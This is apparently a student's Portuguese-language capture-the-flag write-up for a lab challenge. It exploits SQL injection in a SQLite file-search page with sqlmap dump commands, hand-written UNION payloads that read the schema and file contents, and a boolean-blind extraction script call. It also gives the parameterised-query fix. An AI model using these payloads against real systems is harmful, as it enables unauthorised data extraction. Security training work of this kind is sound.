# sqli4 — DropLite: pesquisa de ficheiros injetável, sqlmap → UNION 3 colunas → dump

| | |
|---|---|
| Tipo | sqli |
| Alvo | `http://sqli4.chal.deti:8033` |
| CWEs dados | CWE-89 (SQL Injection) |
| Dicas dadas | "You see names and sizes, never the insides. Ask, then count the answers." (dificuldade: hard) |
| Flag | submetida na plataforma |

## TL;DR (para o exame)

A pesquisa de ficheiros (`q`, GET) vai para uma query SQLite sem parametrização. O sqlmap
encontrou um UNION de 3 colunas (`q=a' UNION ALL SELECT …,<visível>,…-- `). Com `--tables` e
`--dump` saiu o conteúdo (`content`) dos ficheiros, que a app nunca mostra, e a flag estava lá.

## Como reconhecer

- "You see names and sizes, never the insides" = a tabela dos ficheiros tem uma coluna com o
  conteúdo que a página nunca mostra → é aí que está o segredo.
- "Ask, then count the answers" = a solução pensada é boolean blind pela contagem de resultados
  ("N files"): perguntar sim/não e ver se a contagem é 0 ou não.
- CWE-89 + uma caixa de pesquisa = testar `'` no `q`.

## Passo a passo

1. `/` → lista de ficheiros (nome e tamanho) com uma caixa de pesquisa (`?q=`).
2. `'` no `q` → a página muda → injetável.
3. sqlmap no parâmetro:
   ```bash
   sqlmap -u "http://sqli4.chal.deti:8033/<rota>?q=a" --batch
   ```
   → `Parameter: q (GET)` · `Type: UNION query` · `Generic UNION query (NULL) - 3 columns` ·
   `back-end DBMS: SQLite`.
4. Tabelas e dump:
   ```bash
   sqlmap -u "…?q=a" --batch --tables
   sqlmap -u "…?q=a" --batch -T <tabela dos ficheiros> --dump
   ```
5. No dump, a coluna do conteúdo do ficheiro secreto tem a flag.

## Payload / exploit final

Com sqlmap (o que usei):
```bash
export T=http://sqli4.chal.deti:8033
sqlmap -u "$T/<rota>?q=a" --batch --dump-all --exclude-sysdbs
```
À mão, a mesma injeção UNION (3 colunas, a 2.ª é a que aparece):
```
a' UNION SELECT 1,group_concat(name),3 FROM sqlite_master WHERE type='table'--     → tabelas
a' UNION SELECT 1,sql,3 FROM sqlite_master WHERE name='files'--                    → colunas (name, size, content…)
a' UNION SELECT 1,name||' : '||content,3 FROM files--                              → nome + conteúdo de cada ficheiro
```
A forma "pensada" (boolean pela contagem), se o UNION não aparecesse:
```bash
python scripts/sqli/blind_bool.py "$T/<rota>?q={}" --template "zzz' OR ({cond})-- " \
  --true-regex '[1-9][0-9]* file' --dbms sqlite \
  --query "SELECT content FROM files WHERE name='<ficheiro secreto>'"
```

## Porque funciona

O servidor faz algo como `SELECT name, size, … FROM files WHERE name LIKE '%<q>%'` colando o `q`.
A `'` fecha a string e o resto é SQL nosso. Com `UNION` a nossa linha (com o `content`) é
impressa no lugar do nome. Mesmo que nada fosse impresso, a contagem de resultados responde a
perguntas sim/não (`zzz' OR (<condição>)-- ` → 0 ou N ficheiros), o que chega para ler qualquer
valor carácter a carácter.

## Correção

Queries parametrizadas (`… WHERE name LIKE ?`, com `'%' + q + '%'` como parâmetro). E não guardar
segredos onde uma pesquisa pública lhes chega (permissões por ficheiro/utilizador).

## Becos sem saída / notas

- A dica aponta para boolean blind, mas o sqlmap encontrou um UNION refletido, que é bem mais rápido.
  Testar sempre UNION antes de partir para blind.
- O payload do sqlmap usa `CONCAT('qxbxq', …, 'qzzbq')`: são só marcadores para ele encontrar o
  resultado na página.
- Usar sqlmap noutros sítios (login, POST, cookies, JSON): [tools/sqlmap.md](../../../../tools/sqlmap.md).

## Notas relacionadas

- [union-based](../../../../06-sqli/union-based.md)
- [boolean-blind](../../../../06-sqli/boolean-blind.md)
- [sqlmap](../../../../tools/sqlmap.md)
